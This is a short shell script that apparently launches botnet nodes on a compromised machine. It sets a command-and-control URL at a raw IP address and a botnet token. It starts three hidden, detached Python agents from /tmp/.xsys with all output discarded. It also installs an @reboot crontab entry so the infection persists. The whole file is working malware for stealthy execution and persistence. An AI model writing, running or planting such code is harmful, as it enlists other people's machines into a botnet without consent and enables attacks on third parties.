#!/bin/sh
ulimit -n 65535 2>/dev/null || true
AP=$(which python3 2>/dev/null || which python 2>/dev/null)
[ -n "$AP" ] || exit 2
export CENTRAL_URL=http://62.113.115.53 BOTNET_TOKEN=bn-secret-2026
for I in 1 2 3; do
  NODE_NAME="n89_22_54_54_$I" "$AP" -c 'import subprocess,sys; subprocess.Popen([sys.executable, "/tmp/.xsys/a.py"], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)' >/dev/null 2>&1
done
(crontab -l 2>/dev/null | grep -q "/tmp/.xsys/run.sh" || (crontab -l 2>/dev/null; echo "@reboot /bin/sh /tmp/.xsys/run.sh >/dev/null 2>&1")) | crontab - 2>/dev/null
exit 0
